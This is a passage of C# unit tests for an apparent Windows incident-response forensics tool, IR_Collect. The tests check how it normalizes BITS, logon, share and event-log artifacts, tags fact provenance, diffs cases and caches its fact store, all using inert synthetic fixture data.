                    facts[0].ParserNote.IndexOf("cyclic", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool BitsJobNormalizer_ToFacts_unc_derives_share_and_remote_ip()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectBitsU_" + Guid.NewGuid().ToString("N"));
            string csv = Path.Combine(dir, ArtifactNames.BitsJobsCsv);
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(csv,
                    "DisplayName,OwnerAccount,JobState,RemoteName,LocalName,Description,ModificationTime,CreationTime\n" +
                    "MyJob,DOMAIN\\bob,Queued,\\\\10.10.10.10\\Public\\a.txt,C:\\temp\\a.dat,,2020-05-05 10:00:00,2020-05-05 09:00:00\n",
                    new UTF8Encoding(false));
                var facts = BitsJobNormalizer.ToFacts(csv);
                if (facts == null || facts.Count != 1)
                    return false;
                Fact f = facts[0];
                if (!HasEntity(f, "RemoteIP", "10.10.10.10"))
                    return false;
                if (!HasEntity(f, "ShareName", "Public"))
                    return false;
                if (!HasEntity(f, "User", @"DOMAIN\bob"))
                    return false;
                return HasEntity(f, "RemoteName", @"\\10.10.10.10\Public\a.txt");
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        /// <summary>
        /// BITS RemoteName may list multiple targets separated by ';'. One fact, multiple derived ShareName / Workstation / RemoteIP.
        /// </summary>
        private static bool BitsJobNormalizer_ToFacts_multi_segment_remote_name_derives_unc_and_urls()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectBitsMulti_" + Guid.NewGuid().ToString("N"));
            string csv = Path.Combine(dir, ArtifactNames.BitsJobsCsv);
            try
            {
                Directory.CreateDirectory(dir);
                string rn = @"\\srv-one\shareA\x.txt; \\srv-two\shareB\y.txt; http://192.168.0.1/a; https://10.20.30.40/b";
                File.WriteAllText(csv,
                    "DisplayName,OwnerAccount,JobState,RemoteName,LocalName,Description,ModificationTime,CreationTime\n" +
                    "J1,u1,Queued," + rn + ",,,2020-06-06 12:00:00,2020-06-06 11:00:00\n",
                    new UTF8Encoding(false));
                var facts = BitsJobNormalizer.ToFacts(csv);
                if (facts == null || facts.Count != 1)
                    return false;
                Fact f = facts[0];
                if (!HasEntity(f, "RemoteName", rn))
                    return false;
                if (!HasEntity(f, "Workstation", "srv-one") || !HasEntity(f, "Workstation", "srv-two"))
                    return false;
                if (!HasEntity(f, "ShareName", "shareA") || !HasEntity(f, "ShareName", "shareB"))
                    return false;
                if (!HasEntity(f, "RemoteIP", "192.168.0.1") || !HasEntity(f, "RemoteIP", "10.20.30.40"))
                    return false;
                return true;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool LogonSessionNormalizer_ToFacts_maps_user_sid_and_logon_metadata()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectLogon_" + Guid.NewGuid().ToString("N"));
            string csv = Path.Combine(dir, ArtifactNames.LogonSessionsCsv);
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(csv,
                    "ObservedAtUtc,StartTime,LogonId,User,Domain,Sid,LogonType,LogonTypeName,AuthenticationPackage,LogonProcessName\n" +
                    "2026-04-08T12:34:56Z,2026-04-08T11:00:00Z,999,DOMAIN\\alice,DOMAIN,S-1-5-21-1,10,RemoteInteractive,Negotiate,User32\n",
                    new UTF8Encoding(false));
                var facts = LogonSessionNormalizer.ToFacts(csv);
                if (facts == null || facts.Count != 1)
                    return false;
                Fact f = facts[0];
                return string.Equals(f.Action, "RemoteInteractiveSessionObserved", StringComparison.Ordinal) &&
                    HasEntity(f, "User", @"DOMAIN\alice") &&
                    HasEntity(f, "Sid", "S-1-5-21-1") &&
                    HasEntity(f, "LogonType", "10") &&
                    HasEntity(f, "AuthenticationPackage", "Negotiate") &&
                    HasEntity(f, "LogonProcess", "User32") &&
                    f.Time.Year >= 2026;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool NetworkResourceNormalizer_ToFacts_derives_unc_entities()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectNetRes_" + Guid.NewGuid().ToString("N"));
            string csv = Path.Combine(dir, ArtifactNames.NetworkResourcesCsv);
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(csv,
                    "ObservedAtUtc,LocalName,RemoteName,UserName,ConnectionState,ConnectionType,DisplayType,ProviderName,Persistent,Status,Comment\n" +
                    "2026-04-08T12:34:56Z,Z:,\\\\FILE01\\Tools,DOMAIN\\bob,Connected,1,3,Microsoft Windows Network,True,OK,\n",
                    new UTF8Encoding(false));
                var facts = NetworkResourceNormalizer.ToFacts(csv);
                if (facts == null || facts.Count != 1)
                    return false;
                Fact f = facts[0];
                return HasEntity(f, "User", @"DOMAIN\bob") &&
                    HasEntity(f, "Path", @"\\FILE01\Tools") &&
                    HasEntity(f, "RemoteName", @"\\FILE01\Tools") &&
                    HasEntity(f, "Workstation", "FILE01") &&
                    HasEntity(f, "ShareName", "Tools") &&
                    HasEntity(f, "Path", "Z:");
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool ServerConnectionNormalizer_ToFacts_maps_user_share_and_remote_host()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectSrvConn_" + Guid.NewGuid().ToString("N"));
            string csv = Path.Combine(dir, ArtifactNames.ServerConnectionsCsv);
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(csv,
                    "ObservedAtUtc,ComputerName,UserName,ShareName,ActiveTimeSec,IdleTimeSec,ConnectionId,NumberOfFiles,NumberOfUsers\n" +
                    "2026-04-08T12:34:56Z,10.10.10.20,DOMAIN\\carol,ADMIN$,120,5,77,2,1\n",
                    new UTF8Encoding(false));
                var facts = ServerConnectionNormalizer.ToFacts(csv);
                if (facts == null || facts.Count != 1)
                    return false;
                Fact f = facts[0];
                return HasEntity(f, "User", @"DOMAIN\carol") &&
                    HasEntity(f, "ShareName", "ADMIN$") &&
                    HasEntity(f, "RemoteName", "10.10.10.20") &&
                    HasEntity(f, "RemoteIP", "10.10.10.20");
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool FactProvenance_logon_session_uses_system_info_step()
        {
            var fact = new Fact("logon1", DateTime.UtcNow, "LogonSession", "Observed");
            fact.SourceFile = ArtifactNames.LogonSessionsCsv;
            fact.CollectionStep = "unknown";
            fact.CollectionStatus = "unknown";
            fact.CollectionPrivilege = "unknown";
            fact.ParseLevel = FactProvenanceMetadata.UnknownParseLevel;

            var c = new CaseData
            {
                CollectionCoverage = new CollectionCoverageReport
                {
                    Steps = new List<CollectionCoverageStep>
                    {
                        new CollectionCoverageStep { Step = "System Info", Status = "partial" }
                    }
                }
            };

            FactProvenanceHelper.ApplyCaseMetadata(c, new[] { fact });
            return string.Equals(fact.CollectionStep, "System Info", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.CollectionStatus, "partial", StringComparison.OrdinalIgnoreCase);
        }

        private static bool FactProvenance_bits_uses_execution_artifacts_step()
        {
            var fact = new Fact("bits1", DateTime.UtcNow, "BITS", "Transferred");
            fact.SourceFile = ArtifactNames.BitsJobsCsv;
            fact.CollectionStep = "unknown";
            fact.CollectionStatus = "unknown";
            fact.CollectionPrivilege = "unknown";
            fact.ParseLevel = FactProvenanceMetadata.UnknownParseLevel;

            var c = new CaseData
            {
                CollectionCoverage = new CollectionCoverageReport
                {
                    Steps = new List<CollectionCoverageStep>
                    {
                        new CollectionCoverageStep { Step = "Persistence", Status = "complete" },
                        new CollectionCoverageStep { Step = "Execution Artifacts", Status = "partial" }
                    }
                }
            };

            FactProvenanceHelper.ApplyCaseMetadata(c, new[] { fact });
            return string.Equals(fact.CollectionStep, "Execution Artifacts", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.CollectionStatus, "partial", StringComparison.OrdinalIgnoreCase);
        }

        private static bool FactProvenance_wmi_uses_execution_artifacts_step()
        {
            var fact = new Fact("wmi1", DateTime.UtcNow, "WmiPersistence", "Observed");
            fact.SourceFile = ArtifactNames.WmiPersistenceCsv;
            fact.CollectionStep = "unknown";
            fact.CollectionStatus = "unknown";
            fact.CollectionPrivilege = "unknown";
            fact.ParseLevel = FactProvenanceMetadata.UnknownParseLevel;

            var c = new CaseData
            {
                CollectionCoverage = new CollectionCoverageReport
                {
                    Steps = new List<CollectionCoverageStep>
                    {
                        new CollectionCoverageStep { Step = "Persistence", Status = "complete" },
                        new CollectionCoverageStep { Step = "Execution Artifacts", Status = "missing" }
                    }
                }
            };

            FactProvenanceHelper.ApplyCaseMetadata(c, new[] { fact });
            return string.Equals(fact.CollectionStep, "Execution Artifacts", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.CollectionStatus, "missing", StringComparison.OrdinalIgnoreCase);
        }

        private static bool FactProvenance_service_uses_persistence_step()
        {
            var fact = new Fact("svc1", DateTime.UtcNow, "Service", "ServiceConfigurationObserved");
            fact.SourceFile = ArtifactNames.ServicesCsv;
            fact.CollectionStep = "unknown";
            fact.CollectionStatus = "unknown";
            fact.CollectionPrivilege = "unknown";
            fact.ParseLevel = FactProvenanceMetadata.UnknownParseLevel;

            var c = new CaseData
            {
                CollectionCoverage = new CollectionCoverageReport
                {
                    Steps = new List<CollectionCoverageStep>
                    {
                        new CollectionCoverageStep { Step = "Persistence", Status = "complete" }
                    }
                }
            };

            FactProvenanceHelper.ApplyCaseMetadata(c, new[] { fact });
            return string.Equals(fact.CollectionStep, "Persistence", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.CollectionStatus, "complete", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.ParseLevel, FactProvenanceMetadata.StructuredParseLevel, StringComparison.OrdinalIgnoreCase);
        }

        private static bool FactProvenance_stored_credential_uses_system_info_step()
        {
            var fact = new Fact("cred1", DateTime.UtcNow, "StoredCredential", "StoredCredentialObserved");
            fact.SourceFile = ArtifactNames.StoredCredentialsTxt;
            fact.CollectionStep = "unknown";
            fact.CollectionStatus = "unknown";
            fact.CollectionPrivilege = "unknown";
            fact.ParseLevel = FactProvenanceMetadata.UnknownParseLevel;

            var c = new CaseData
            {
                CollectionCoverage = new CollectionCoverageReport
                {
                    Steps = new List<CollectionCoverageStep>
                    {
                        new CollectionCoverageStep { Step = "System Info", Status = "partial" }
                    }
                }
            };

            FactProvenanceHelper.ApplyCaseMetadata(c, new[] { fact });
            return string.Equals(fact.CollectionStep, "System Info", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.CollectionStatus, "partial", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.ParseLevel, FactProvenanceMetadata.RawArtifactDerivedParseLevel, StringComparison.OrdinalIgnoreCase);
        }

        private static bool FactProvenance_kerberos_ticket_uses_system_info_step()
        {
            var fact = new Fact("kerb1", DateTime.UtcNow, "KerberosTicketCache", "KerberosTicketCached");
            fact.SourceFile = ArtifactNames.KerberosTicketsTxt;
            fact.CollectionStep = "unknown";
            fact.CollectionStatus = "unknown";
            fact.CollectionPrivilege = "unknown";
            fact.ParseLevel = FactProvenanceMetadata.UnknownParseLevel;

            var c = new CaseData
            {
                CollectionCoverage = new CollectionCoverageReport
                {
                    Steps = new List<CollectionCoverageStep>
                    {
                        new CollectionCoverageStep { Step = "System Info", Status = "complete" }
                    }
                }
            };

            FactProvenanceHelper.ApplyCaseMetadata(c, new[] { fact });
            return string.Equals(fact.CollectionStep, "System Info", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.CollectionStatus, "complete", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.ParseLevel, FactProvenanceMetadata.RawArtifactDerivedParseLevel, StringComparison.OrdinalIgnoreCase);
        }

        private static bool FactProvenance_memory_acquisition_uses_memory_acquisition_step()
        {
            var fact = new Fact("memacq1", DateTime.UtcNow, "MemoryAcquisition", "MemoryAcquisitionComplete");
            fact.SourceFile = ArtifactNames.MemoryAcquisitionJson;
            fact.CollectionStep = "unknown";
            fact.CollectionStatus = "unknown";
            fact.CollectionPrivilege = "unknown";
            fact.ParseLevel = FactProvenanceMetadata.UnknownParseLevel;

            var c = new CaseData
            {
                CollectionCoverage = new CollectionCoverageReport
                {
                    Steps = new List<CollectionCoverageStep>
                    {
                        new CollectionCoverageStep { Step = "Memory acquisition", Status = "complete" }
                    }
                }
            };

            FactProvenanceHelper.ApplyCaseMetadata(c, new[] { fact });
            return string.Equals(fact.CollectionStep, "Memory acquisition", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.CollectionStatus, "complete", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.ParseLevel, FactProvenanceMetadata.SynthesizedParseLevel, StringComparison.OrdinalIgnoreCase);
        }

        private static bool FactProvenance_memory_analysis_uses_memory_analysis_step()
        {
            var fact = new Fact("memana1", DateTime.UtcNow, "MemoryAnalysis", "MemoryAnalysisPartial");
            fact.SourceFile = ArtifactNames.MemoryAnalysisJson;
            fact.CollectionStep = "unknown";
            fact.CollectionStatus = "unknown";
            fact.CollectionPrivilege = "unknown";
            fact.ParseLevel = FactProvenanceMetadata.UnknownParseLevel;

            var c = new CaseData
            {
                CollectionCoverage = new CollectionCoverageReport
                {
                    Steps = new List<CollectionCoverageStep>
                    {
                        new CollectionCoverageStep { Step = "Memory analysis handoff", Status = "partial" }
                    }
                }
            };

            FactProvenanceHelper.ApplyCaseMetadata(c, new[] { fact });
            return string.Equals(fact.CollectionStep, "Memory analysis handoff", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.CollectionStatus, "partial", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(fact.ParseLevel, FactProvenanceMetadata.SynthesizedParseLevel, StringComparison.OrdinalIgnoreCase);
        }

        private static bool Timeline_unified_jumplist_row_count_equals_activity_only_not_jump_csv_dup()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectTlJl_" + Guid.NewGuid().ToString("N"));
            string activity = Path.Combine(dir, ArtifactNames.ActivityTimelineCsv);
            string jump = Path.Combine(dir, ArtifactNames.JumpListsCsv);
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(activity,
                    "Time,Source,Action,Path,User,Details\n" +
                    "2021-01-01 10:00:00,JumpList,Recent,C:\\\\Windows\\\\notepad.exe,u1,\n",
                    new UTF8Encoding(false));
                File.WriteAllText(jump,
                    "Time,Source,AppId,Path,User,Details\n" +
                    "2021-01-01 10:00:00,Automatic,app1,C:\\\\Windows\\\\notepad.exe,u1,\n",
                    new UTF8Encoding(false));
                var actFacts = ActivityTimelineNormalizer.ToFacts(activity);
                var jlFacts = JumpListNormalizer.ToFacts(jump);
                int jumpRowsInActivity = actFacts.Count(f => f != null && string.Equals(f.Source, "JumpList", StringComparison.OrdinalIgnoreCase));
                if (jumpRowsInActivity != 1 || jlFacts.Count != 1)
                    return false;
                // If MainFormTimeline wrongly added jlFacts again, JumpList-shaped timeline rows would be jumpRowsInActivity + jlFacts.Count.
                int unifiedJumpListTimelineRows = jumpRowsInActivity;
                int wouldDoubleCount = jumpRowsInActivity + jlFacts.Count;
                return unifiedJumpListTimelineRows == 1 && wouldDoubleCount == 2;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        /// <summary>Hits <see cref="IR_Collect.MainForm.BuildTimelineEventsForSelfTest"/> â†’ real BuildTimelineEvents (WP-D Jump List dedupe).</summary>
        private static bool BuildTimelineEvents_MainForm_path_jumplist_single_when_activity_and_jump_csv_present()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectTlMain_" + Guid.NewGuid().ToString("N"));
            string activity = Path.Combine(dir, ArtifactNames.ActivityTimelineCsv);
            string jump = Path.Combine(dir, ArtifactNames.JumpListsCsv);
            const string destPath = @"C:\Windows\notepad.exe";
            IR_Collect.MainForm form = null;
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(activity,
                    "Time,Source,Action,Path,User,Details\n" +
                    "2021-02-02 11:22:33,JumpList,Recent," + destPath + ",userA,\n",
                    new UTF8Encoding(false));
                File.WriteAllText(jump,
                    "Time,Source,AppId,Path,User,Details\n" +
                    "2021-02-02 11:22:33,Automatic,appZ," + destPath + ",userA,\n",
                    new UTF8Encoding(false));

                var c = new CaseData();
                c.ExtractPath = dir;
                c.CachePath = dir;
                c.Hostname = "SelfTestHost";
                c.MftEntries = null;

                form = new IR_Collect.MainForm();
                List<IR_Collect.MainForm.TimelineEvent> events = form.BuildTimelineEventsForSelfTest(c);
                if (events == null)
                    return false;

                int jlTimeline = 0;
                for (int i = 0; i < events.Count; i++)
                {
                    IR_Collect.MainForm.TimelineEvent ev = events[i];
                    if (ev == null || !string.Equals(ev.Source, "JumpList", StringComparison.OrdinalIgnoreCase))
                        continue;
                    if (ev.EntityRefs == null)
                        continue;
                    for (int j = 0; j < ev.EntityRefs.Count; j++)
                    {
                        EntityRef er = ev.EntityRefs[j];
                        if (er == null)
                            continue;
                        if (!string.Equals(er.Type, "Path", StringComparison.OrdinalIgnoreCase))
                            continue;
                        if (string.Equals(er.Value, destPath, StringComparison.OrdinalIgnoreCase))
                        {
                            jlTimeline++;
                            break;
                        }
                    }
                }

                return jlTimeline == 1;
            }
            finally
            {
                if (form != null)
                {
                    form.Dispose();
                    form = null;
                }
                TryDeleteDir(dir);
            }
        }

        private static bool AtomicFile_failure_preserves_published_output_and_cleans_staging()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectAtomic_" + Guid.NewGuid().ToString("N"));
            string output = Path.Combine(dir, "canonical.csv");
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(output, "trusted", new UTF8Encoding(false));

                bool failed = false;
                try
                {
                    AtomicFile.WriteText(output, new UTF8Encoding(false), delegate(StreamWriter writer)
                    {
                        writer.Write("partial");
                        throw new InvalidOperationException("simulated writer failure");
                    });
                }
                catch (InvalidOperationException)
                {
                    failed = true;
                }

                if (!failed || File.ReadAllText(output, Encoding.UTF8) != "trusted")
                    return false;
                if (Directory.GetFiles(dir, ".canonical.csv.partial-*.tmp", SearchOption.TopDirectoryOnly).Length != 0)
                    return false;

                AtomicFile.WriteAllText(output, "complete", new UTF8Encoding(false));
                return File.ReadAllText(output, Encoding.UTF8) == "complete" &&
                    Directory.GetFiles(dir, ".canonical.csv.partial-*.tmp", SearchOption.TopDirectoryOnly).Length == 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool DiffBuilder_detects_added_modified_and_reverse_removed_facts()
        {
            CaseData baseline = CreateDiffCase("baseline");
            CaseData target = CreateDiffCase("target");

            baseline.FactStore.Facts.Add(CreateDiffFact("p-good", "Process", "Executed", "Path", @"C:\Windows\good.exe", "good"));
            target.FactStore.Facts.Add(CreateDiffFact("p-good", "Process", "Executed", "Path", @"C:\Windows\good.exe", "good"));

            baseline.FactStore.Facts.Add(CreateDiffFact("svc-a", "Service", "ServiceConfigurationObserved", "ServiceName", "SvcA", "StartMode=Manual"));
            target.FactStore.Facts.Add(CreateDiffFact("svc-a", "Service", "ServiceConfigurationObserved", "ServiceName", "SvcA", "StartMode=Auto"));

            target.FactStore.Facts.Add(CreateDiffFact("p-evil", "Process", "Executed", "Path", @"C:\Temp\evil.exe", "evil"));
            target.FactStore.Facts.Add(CreateDiffFact("autorun-new", "Autorun", "Persist", "RegistryKey", @"HKLM\Software\Run\Evil", "evil autorun"));
            target.FactStore.Facts.Add(CreateDiffFact("service-new", "Service", "ServiceConfigurationObserved", "ServiceName", "SvcNew", "StartMode=Auto"));
            target.FactStore.Facts.Add(CreateDiffFact("task-new", "ScheduledTask", "TaskConfigurationObserved", "TaskName", @"\Nine\Evil", "enabled"));
            target.FactStore.Facts.Add(CreateDiffFact("hash-new", "MFT", "FileObserved", "Hash", new string('a', 64), "new file hash"));

            DiffReport forward = DiffBuilder.Build(baseline, target);
            if (forward == null || forward.DiffSchema != "diff_v1" || forward.ChangeCount != 6) return false;
            if (forward.BaselineRef == null || forward.BaselineRef.CollectionCoverageStatus != "complete") return false;
            if (!HasDiffChange(forward, "Process", "Added", "Path:c:\\temp\\evil.exe")) return false;
            if (!HasDiffChange(forward, "Persistence", "Added", "RegistryKey:hklm\\software\\run\\evil")) return false;
            if (!HasDiffChange(forward, "Persistence", "Added", "ServiceName:svcnew")) return false;
            if (!HasDiffChange(forward, "Persistence", "Added", "TaskName:\\nine\\evil")) return false;
            if (!HasDiffChange(forward, "File", "Added", "Hash:" + new string('a', 64))) return false;
            if (!HasDiffChange(forward, "Persistence", "Modified", "ServiceName:svca")) return false;
            if (forward.Changes.Any(x => string.Equals(x.EntityKey, "Path:c:\\windows\\good.exe", StringComparison.OrdinalIgnoreCase))) return false;
            DiffChange serviceChange = forward.Changes.FirstOrDefault(x =>
                string.Equals(x.EntityKey, "ServiceName:svca", StringComparison.OrdinalIgnoreCase));
            if (serviceChange == null || serviceChange.Confidence != "High") return false;
            DiffChange processChange = forward.Changes.FirstOrDefault(x =>
                string.Equals(x.EntityKey, "Path:c:\\temp\\evil.exe", StringComparison.OrdinalIgnoreCase));
            DiffFactReference processRef = processChange != null ? processChange.TargetFactRefs.FirstOrDefault() : null;
            if (processRef == null || processRef.ParseLevel != FactProvenanceMetadata.StructuredParseLevel ||
                processRef.CollectionStatus != "complete" || processRef.SourceFile != "Process.csv") return false;

            DiffReport reverse = DiffBuilder.Build(target, baseline);
            return reverse.ChangeCount == 6 &&
                HasDiffChange(reverse, "Process", "Removed", "Path:c:\\temp\\evil.exe") &&
                HasDiffChange(reverse, "Persistence", "Modified", "ServiceName:svca");
        }

        private static bool FactStoreBuildCache_reuses_unchanged_case()
        {
            string work = CreateTempDir("IRCollectFactCacheReuse_");
            try
            {
                string evidence = Path.Combine(work, "evidence");
                string cache = Path.Combine(work, "cache");
                Directory.CreateDirectory(evidence);
                WriteFactStoreCacheFixtures(evidence, false, false);

                CaseData firstCase = CreateFactStoreCacheCase(evidence, Path.Combine(work, "analysis1"));
                FactStoreBuildResult first = FactStoreBuildCoordinator.Build(firstCase, true, true, cache);
                if (first.Store == null || first.Store.Count != 2 || first.BuildMode != "Full" ||
                    !first.CacheWritten || !File.Exists(first.CachePath))
                    return false;

                CaseData secondCase = CreateFactStoreCacheCase(evidence, Path.Combine(work, "analysis2"));
                FactStoreBuildResult second = FactStoreBuildCoordinator.Build(secondCase, true, true, cache);
                return second.Store != null &&
                    second.Store.Count == first.Store.Count &&
                    second.BuildMode == "Reused" &&
                    second.ReusedGroups.Contains("All") &&
                    secondCase.FactStoreBuildMode == "Reused";
            }
            finally
            {
                TryDeleteDir(work);
            }
        }

        private static bool FactStoreBuildCache_reuses_normalization_warnings()
        {
            string work = CreateTempDir("IRCollectFactCacheWarnings_");
            try
            {
                string evidence = Path.Combine(work, "evidence");
                string cache = Path.Combine(work, "cache");
                Directory.CreateDirectory(evidence);
                WriteFactStoreCacheFixtures(evidence, false, false);

                const string warning = "CSV normalization was truncated at 500000 rows: synthetic.csv";
                CaseData firstCase = CreateFactStoreCacheCase(evidence, Path.Combine(work, "analysis1"));
                firstCase.LoadWarnings.Add(warning);
                FactStoreBuildResult first = FactStoreBuildCoordinator.Build(firstCase, true, true, cache);
                if (first.Store == null || !first.CacheWritten) return false;

                CaseData secondCase = CreateFactStoreCacheCase(evidence, Path.Combine(work, "analysis2"));
                FactStoreBuildResult second = FactStoreBuildCoordinator.Build(secondCase, true, false, cache);
                return second.Store != null && second.BuildMode == "Reused" &&
                    secondCase.LoadWarnings.Any(x => string.Equals(x, warning, StringComparison.Ordinal));
            }
            finally
            {
                TryDeleteDir(work);
            }
        }

        private static bool FactStoreBuildCache_rebuilds_only_changed_eventlog()
        {
            string work = CreateTempDir("IRCollectFactCacheEvent_");
            try
            {
                string evidence = Path.Combine(work, "evidence");
                string cache = Path.Combine(work, "cache");
                Directory.CreateDirectory(evidence);
                WriteFactStoreCacheFixtures(evidence, false, false);

                CaseData firstCase = CreateFactStoreCacheCase(evidence, Path.Combine(work, "analysis1"));
                FactStoreBuildResult first = FactStoreBuildCoordinator.Build(firstCase, true, true, cache);
                if (first.Store == null || first.Store.Count != 2) return false;

                WriteFactStoreCacheFixtures(evidence, true, false);
                CaseData changedCase = CreateFactStoreCacheCase(evidence, Path.Combine(work, "analysis2"));
                FactStoreBuildResult changed = FactStoreBuildCoordinator.Build(changedCase, true, true, cache);
                if (changed.Store == null || changed.BuildMode != "Incremental") return false;
                if (!changed.RebuiltGroups.Contains("EventLog:Security") ||
                    !changed.ReusedGroups.Contains("Non-EventLog"))
                    return false;

                int processFacts = changed.Store.Facts.Count(x =>
                    string.Equals(x.Source, ProcessNormalizer.SourceName, StringComparison.Ordinal));
                List<Fact> eventFacts = changed.Store.Facts.Where(x =>
                    string.Equals(x.Source, "EventLog:Security", StringComparison.Ordinal)).ToList();
                return processFacts == 1 && eventFacts.Count == 2 &&
                    eventFacts.Any(x => HasEntity(x, "EventId", "1102")) &&
                    eventFacts.Any(x => HasEntity(x, "EventId", "4624"));
            }
            finally
            {
                TryDeleteDir(work);
            }
        }

        private static bool FactStoreBuildCache_non_event_change_falls_back_full()
        {
            string work = CreateTempDir("IRCollectFactCacheFull_");
            try
            {
                string evidence = Path.Combine(work, "evidence");
                string cache = Path.Combine(work, "cache");
                Directory.CreateDirectory(evidence);
                WriteFactStoreCacheFixtures(evidence, false, false);

                CaseData firstCase = CreateFactStoreCacheCase(evidence, Path.Combine(work, "analysis1"));
                FactStoreBuildResult first = FactStoreBuildCoordinator.Build(firstCase, true, true, cache);
                if (first.Store == null || first.BuildMode != "Full") return false;

                WriteFactStoreCacheFixtures(evidence, false, true);
                CaseData changedCase = CreateFactStoreCacheCase(evidence, Path.Combine(work, "analysis2"));
                FactStoreBuildResult changed = FactStoreBuildCoordinator.Build(changedCase, true, true, cache);
                int processFacts = changed.Store != null ? changed.Store.Facts.Count(x =>
                    string.Equals(x.Source, ProcessNormalizer.SourceName, StringComparison.Ordinal)) : 0;
                return changed.BuildMode == "Full" &&
                    changed.Detail.IndexOf("require a full rebuild", StringComparison.OrdinalIgnoreCase) >= 0 &&
                    processFacts == 2;
            }
            finally
            {
                TryDeleteDir(work);
            }
        }

        private static bool FactStoreBuildCache_corrupt_cache_falls_back_full()
        {
            string work = CreateTempDir("IRCollectFactCacheCorrupt_");
            try
            {
                string evidence = Path.Combine(work, "evidence");
                string cache = Path.Combine(work, "cache");
                Directory.CreateDirectory(evidence);
                WriteFactStoreCacheFixtures(evidence, false, false);

                CaseData firstCase = CreateFactStoreCacheCase(evidence, Path.Combine(work, "analysis1"));
                FactStoreBuildResult first = FactStoreBuildCoordinator.Build(firstCase, true, true, cache);
                if (first.Store == null || first.BuildMode != "Full" || !File.Exists(first.CachePath))
                    return false;

                File.WriteAllText(first.CachePath, "not-a-gzip-cache", new UTF8Encoding(false));
                CaseData secondCase = CreateFactStoreCacheCase(evidence, Path.Combine(work, "analysis2"));
                FactStoreBuildResult second = FactStoreBuildCoordinator.Build(secondCase, true, false, cache);
                return second.Store != null &&
                    second.Store.Count == first.Store.Count &&
                    second.BuildMode == "Full" &&
                    second.Detail.IndexOf("could not be read", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(work);
            }
        }

        private static bool FactStoreAutoBuild_rebuilds_stale_store()
        {
            var c = new CaseData
            {
                FactStore = new FactStore(),
                FactStoreFreshnessStatus = "fresh"
            };
            c.FactStore.AppendFacts(new[]
            {
                new Fact("cache-test", DateTime.UtcNow, "Process", "Observed")
            });

            if (IR_Collect.MainForm.ShouldAutoBuildFactStore("0", c)) return false;
            if (IR_Collect.MainForm.ShouldAutoBuildFactStore("1", c)) return false;
            c.FactStoreFreshnessStatus = "stale";
            return IR_Collect.MainForm.ShouldAutoBuildFactStore("1", c);
        }

        private static void WriteFactStoreCacheFixtures(string evidence, bool addEvent, bool addProcess)
        {
            string processHeader = "PID,Name,Path,CommandLine,StartTime,User,SHA256,SignatureStatus,Signer,PPID,SessionId,ThreadCount,WorkingSetSize\r\n";
            string processRows = "100,good.exe,C:\\Windows\\good.exe,C:\\Windows\\good.exe,2026-01-01 00:00:00,SYSTEM,,,,,,,\r\n";
            if (addProcess)
                processRows += "200,new.exe,C:\\Temp\\new.exe,C:\\Temp\\new.exe,2026-01-01 00:10:00,user,,,,,,,\r\n";
            File.WriteAllText(Path.Combine(evidence, ArtifactNames.ProcessListCsv), processHeader + processRows, new UTF8Encoding(false));

            string eventDir = Path.Combine(evidence, "EventLogs");
            Directory.CreateDirectory(eventDir);
            var rows = new List<string[]>
            {
                BuildEventLogRow("2026-01-01T00:01:00Z", "1102", "Microsoft-Windows-Security-Auditing", "Audit log cleared.", "")
            };
            if (addEvent)
                rows.Add(BuildEventLogRow("2026-01-01T00:02:00Z", "4624", "Microsoft-Windows-Security-Auditing", "Logon.", "TargetUserName=alice"));
            WriteEventLogCsv(Path.Combine(eventDir, "Security_filtered.csv"), rows);
        }

        private static CaseData CreateFactStoreCacheCase(string evidence, string analysis)
        {
            Directory.CreateDirectory(analysis);
            EvidenceManifestResult manifest = EvidenceManifest.HashFolder(evidence);
            var c = new CaseData
            {
                CaseID = "cache-case",
                Hostname = "CACHE-HOST",
                ExtractPath = evidence,
                EvidencePath = evidence,
                AnalysisPath = analysis,
                CachePath = analysis,
                SourceFormat = "folder",
                EvidenceFiles = manifest.Files,
                EvidenceDigest = manifest.Digest
            };
            string process = Path.Combine(evidence, ArtifactNames.ProcessListCsv);
            string eventLog = Path.Combine(evidence, "EventLogs", "Security_filtered.csv");
            c.Artifacts[ArtifactNames.ProcessListCsv] = process;
            c.Artifacts[Path.Combine("EventLogs", "Security_filtered.csv")] = eventLog;
            return c;
        }

        private static bool DiffCli_compares_readonly_folders_and_writes_diff_v1()
        {
